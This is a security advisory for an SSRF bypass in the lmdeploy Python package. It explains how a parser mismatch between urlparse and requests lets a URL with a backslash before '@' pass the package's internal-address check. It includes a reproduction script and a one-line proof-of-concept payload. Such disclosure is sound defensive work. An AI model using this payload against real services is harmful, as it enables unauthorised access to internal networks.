---
id: "ghsa-39wr-7q6h-cf68"
title: "GHSA-39wr-7q6h-cf68: LMDeploy has an SSRF bypass"
aliases:
  - "GHSA-39wr-7q6h-cf68"
  - "CVE-2026-123818"
order: 79739081
ghsa:
  id: "GHSA-39wr-7q6h-cf68"
  severity: "HIGH"
  published: "2026-09-18T17:14:06Z"
  modified: "2026-11-09T21:19:58Z"
  ecosystems:
    - "PyPI"
  packages:
    - "lmdeploy"
  cwes:
    - "CWE-436"
    - "CWE-918"
---

# GHSA-39wr-7q6h-cf68: LMDeploy has an SSRF bypass

| Field | Value |
| --- | --- |
| Advisory | GHSA-39wr-7q6h-cf68 |
| Aliases | CVE-2026-123818 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Weaknesses | [CWE-436](https://cwe.mitre.org/data/definitions/436.html), [CWE-918](https://cwe.mitre.org/data/definitions/918.html) |
| Published | 2026-09-18T17:14:06Z |
| Modified | 2026-11-09T21:19:58Z |
| Reviewed by GitHub | 2026-09-18T17:14:06Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | lmdeploy | introduced 0.12.3, fixed 0.15.0 |  |

## Details

##### Summary
The URL checking logic in lmdeploy has a logical flaw that could be bypassed by attackers, leading to SSRF attacks.

##### Details
The current lmdeploy project uses `_is_safe_url` to validate the input URL. The main logic is to perform security checks on the host portion of the URL extracted by urlparse to prevent SSRF attacks.
QQ20260416-203956-16-1
However, there are indeed differences in parsing between urlparse and the library that actually sends the request. Currently, almost all application scenarios in this project involve first using `_is_safe_url` for URL validation, and then using requests.Session().get to send the request.
QQ20260416-204053-16-2
The core issue: `urlparse()` and `requests` disagree on which host a URL like `http://127.0.0.1:6666\@1.1.1.1` points to:

- `urlparse()` treats `\` as a regular character and `@` as the userinfo-host delimiter, so it extracts hostname as 1.1.1.1 (public)
- `requests` treats `\` as a path character, connecting to `127.0.0.1` (internal)

Below is a test code I wrote following the code.
```
from urllib.parse import urlparse
import ipaddress
import socket
import requests


def _is_safe_url(url: str) -> tuple[bool, str]:
    """Check if the URL is safe to fetch (not internal/private)."""
    try:
        parsed = urlparse(url)
        if parsed.scheme not in ("http", "https"):
            return False, f"Unsupported scheme: {parsed.scheme}"

        hostname = parsed.hostname
        if not hostname:
            return False, "Could not parse hostname from URL"

        # check all IPs (IPv4 + IPv6) using getaddrinfo
        try:
            infos = socket.getaddrinfo(hostname, None)
        except socket.gaierror:
            return False, "Hostname resolution failed"

        for info in infos:
            ip = ipaddress.ip_address(info[4][0])
            # block any IP that is not globally routable (covers private, loopback,
            # link-local, multicast, reserved, unspecified, etc.)
            if not ip.is_global:
                return False, f"Blocked non-global IP detected: {ip}"

        return True, "URL is safe"
    except Exception as e:
        return False, f"URL validation failed: {str(e)}"


# url = "http://127.0.0.1:6666"
url = "http://127.0.0.1:6666\@1.1.1.1"
is_safe, reason = _is_safe_url(url)
if not is_safe:
    raise ValueError(f"URL is blocked for security reasons: {reason}")

fetch_timeout = 10

client = requests.Session()
client.max_redirects = 3
response = client.get(url, timeout=fetch_timeout, allow_redirects=True)
```
When an attacker uses http://127.0.0.1:6666/, the existing detection logic can detect that this is an internal network address and block it.
QQ20260416-204234-16-3
However, when an attacker uses `http://127.0.0.1:6666\@1.1.1.1`, the detection logic resolves the host to `1.1.1.1`, which is a public IP address, thus passing the verification. But in the actual request process, this URL is forwarded by requests.get to `http://127.0.0.1:6666/`, bypassing the detection and achieving an SSRF attack.

QQ20260416-204319-16-4

##### PoC
```
http://127.0.0.1:6666\@1.1.1.1
```

##### Impact
SSRF

## References

- WEB: <https://github.com/InternLM/lmdeploy/security/advisories/GHSA-39wr-7q6h-cf68>
- PACKAGE: <https://github.com/InternLM/lmdeploy>
- WEB: <https://github.com/InternLM/lmdeploy/releases/tag/v0.15.0>
